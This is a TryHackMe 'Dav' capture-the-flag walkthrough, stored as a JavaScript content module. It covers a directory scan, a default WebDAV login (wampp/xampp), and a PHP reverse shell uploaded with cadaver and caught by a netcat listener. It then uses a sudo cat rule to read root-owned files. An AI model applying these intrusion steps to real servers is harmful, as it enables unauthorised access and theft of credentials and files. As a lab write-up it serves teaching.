// Dav (TryHackMe). Both flags are blurred in my screenshots and hidden in text. IPs are left as they were.
import { term, fig, why, step, hidden } from "../helpers.mjs";

const KR = {};                                                                     // my machine
const D = { who: "shell", prompt: "dav:/webdav/&gt;", title: "cadaver — dav.thm" }; // inside cadaver
const S = { who: "shell", user: "www-data", host: "ubuntu", cwd: "/" };             // reverse shell as www-data

export default {
  slug: "dav",
  title: "Dav",
  platform: "TryHackMe",
  diff: "easy",
  os: "Linux",
  date: "2026-12-08",
  room: "https://tryhackme.com/room/bsidesgtdav",
  tools: ["nmap", "gobuster", "cadaver", "netcat", "revshells.com"],
  tags: ["webdav", "default-credentials", "file-upload", "php", "reverse-shell", "sudo", "cat"],
  path: ["nmap (Apache on 80)", "gobuster finds /webdav (401)", "default login wampp / xampp", "PHP reverse shell uploaded with cadaver", "shell as www-data", "sudo cat reads root.txt"],
  summary: "Dav is an easy TryHackMe box with only Apache on port 80. A directory scan found /webdav behind a login, and a common WebDAV default login opened it. I uploaded a PHP reverse shell with cadaver, ran it from the browser and got a shell as www-data. sudo let www-data run cat as root, so I read the root flag without needing a root shell.",
  description: "TryHackMe Dav walkthrough: gobuster finds /webdav, the default wampp / xampp login opens it, a PHP reverse shell is uploaded with cadaver, and sudo cat reads root.txt.",
  banner: "/images/dav/room.webp",
  sections: [
    { id: "q1", h: "Q1. user.txt", body:
      step(1, "Scan the target",
        "<p>I run a service and version scan on the top 1000 ports.</p>" +
        term({ ...KR, cmds: ["nmap -sVC -Pn -T3 dav.thm"], mark: ["80/tcp open"], out:
`Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 14:40 +0300
Nmap scan report for dav.thm (10.49.185.68)
Host is up (0.063s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.18 (Ubuntu)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.12 seconds` }) +
        "<p>Only port 80 is open: Apache 2.4.18 on Ubuntu.</p>" +
        "<p>One service only, so the way in is the web server.</p>") +

      step(2, "Check the web root",
        fig("/images/dav/apache-default.webp", "http://dav.thm/ shows the default Apache page.") +
        "<p>Nothing useful on the page, so I look for hidden folders.</p>") +

      step(3, "Brute-force directories",
        term({ ...KR, cmds: ["gobuster dir -u http://dav.thm -w /usr/share/wordlists/dirb/big.txt"], mark: ["webdav "], out:
`===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) &amp; Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://dav.thm
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/big.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htpasswd            (Status: 403) [Size: 291]
.htaccess            (Status: 403) [Size: 291]
server-status        (Status: 403) [Size: 295]
webdav               (Status: 401) [Size: 454]
Progress: 20469 / 20469 (100.00%)
===============================================================
Finished
===============================================================` }) +
        "<p><code>/webdav</code> answers 401: it exists but needs a login.</p>" +
        "<p>The 403 hits (<code>.htaccess</code>, <code>server-status</code>) are normal Apache protections. <code>/webdav</code> returns <code>401 Unauthorized</code>, so it is a real folder behind HTTP Basic auth.</p>") +

      step(4, "Open /webdav",
        fig("/images/dav/webdav-login.webp", "The browser asks for a username and password.") +
        "<p>WebDAV is an HTTP extension that lets users upload and manage files on the server. If I can log in, I may be able to upload my own code.</p>") +

      step(5, "Look for default credentials",
        "<p>I search for WebDAV default logins.</p>" +
        fig("/images/dav/creds-search.webp", "Searching for webdav default username and password.") +
        fig("/images/dav/creds-list.webp", "A public list of common WebDAV default logins.") +
        "<p>I try the first pair: <code>wampp</code> / <code>xampp</code>.</p>") +

      step(6, "Log in to /webdav",
        fig("/images/dav/webdav-index.webp", "wampp / xampp works and the folder index loads.") +
        "<p>The default login works. The folder holds one file, <code>passwd.dav</code>.</p>") +

      step(7, "Connect with cadaver",
        "<p><code>cadaver</code> is a command-line WebDAV client. I need it to upload files with <code>put</code>.</p>" +
        term({ cmds: ["cadaver http://dav.thm/webdav/"], out:
`Authentication required for webdav on server \`dav.thm':
Username: wampp
Password:
dav:/webdav/&gt; ls
Listing collection \`/webdav/': succeeded.
        passwd.dav                            44  Aug 26  2019` }) +
        "<p>cadaver logs in with the same credentials and lists the folder.</p>") +

      step(8, "Prepare a PHP reverse shell",
        fig("/images/dav/revshells.webp", "revshells.com, PHP PentestMonkey payload, my IP and port 1234.") +
        "<p>I set my attack IP and port <code>1234</code>, then save the payload as <code>reversshelldav.php</code>.</p>") +

      step(9, "Upload the shell",
        term({ ...D, mark: ["reversshelldav.php   "], cmds: [{ c: "put reversshelldav.php", out:
`Uploading reversshelldav.php to \`/webdav/reversshelldav.php':
Progress: [=============================&gt;]  100.0% of 2591 bytes succeeded.` },
          { c: "ls -l", out:
`Listing collection \`/webdav/-l/': failed:
404 Not Found` },
          { c: "ls", out:
`Listing collection \`/webdav/': succeeded.
        passwd.dav                            44  Aug 26  2019
        reversshelldav.php                  2591  Dec  8 16:47` }] }) +
        "<p><code>put</code> succeeds and the file shows in the listing.</p>" +
        "<p><code>ls -l</code> fails because cadaver reads <code>-l</code> as a folder name; plain <code>ls</code> works.</p>") +

      step(10, "Start a listener",
        term({ cmds: ["nc -lvnp 1234"], out: "listening on [any] 1234 ..." }) +
        "<p>netcat waits on port 1234.</p>") +

      step(11, "Run the shell from the browser",
        fig("/images/dav/webdav-shell.webp", "The uploaded file is served from /webdav.") +
        "<p>I click <code>reversshelldav.php</code> while still logged in. Apache runs it as PHP and it connects back to my listener.</p>" +
        why("WebDAV lets a logged-in user write files with <code>PUT</code>. The upload folder sits inside the web root, and Apache runs any <code>.php</code> file there. So a file I upload is executed by the server the moment I request it, as the Apache user.")) +

      step(12, "Catch the shell",
        term({ cmds: ["nc -lvnp 1234"], mark: ["uid=33"], out:
`listening on [any] 1234 ...
connect to [192.168.137.189] from (UNKNOWN) [10.49.185.68] 45970
Linux ubuntu 4.4.0-159-generic #187-Ubuntu SMP Thu Aug 1 16:28:06 UTC 2019 x86_64 x86_64 x86_64 GNU/Linux
 05:48:22 up  2:12,  0 users,  load average: 0.00, 0.00, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
bash: cannot set terminal process group (718): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ubuntu:/$ whoami
www-data` }) +
        "<p>I am <code>www-data</code>, the Apache user.</p>") +

      step(13, "Find and read user.txt",
        term({ ...S, cmds: [{ c: "find / -type f -name user.txt 2&gt;/dev/null", out: "/home/merlin/user.txt" }, { c: "cat /home/merlin/user.txt", out: hidden(10) }] }) +
        "<p><code>2&gt;/dev/null</code> hides the permission errors. The file is world-readable, so www-data can read it.</p>")
    },

    { id: "q2", h: "Q2. root.txt", body:
      step(1, "Check sudo rights",
        term({ ...S, cmds: ["sudo -l"], mark: ["NOPASSWD"], out:
`Matching Defaults entries for www-data on ubuntu:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\\:/snap/bin

User www-data may run the following commands on ubuntu:
    (ALL) NOPASSWD: /bin/cat` }) +
        "<p>www-data can run <code>/bin/cat</code> as root with no password.</p>" +
        "<p><code>NOPASSWD</code> means sudo does not ask for a password I do not have.</p>") +

      step(2, "Read root.txt with sudo cat",
        term({ ...S, cmds: ["sudo cat /root/root.txt"], out: hidden(10) }) +
        "<p>I never need a root shell; reading one file is enough.</p>" +
        why("sudo runs <code>cat</code> as root, and root can read every file. So a sudo rule for <code>cat</code> is the same as read access to the whole disk: <code>/root/root.txt</code>, <code>/etc/shadow</code>, SSH keys. GTFOBins lists <code>cat</code> under sudo for this reason."))
    }
  ]
};
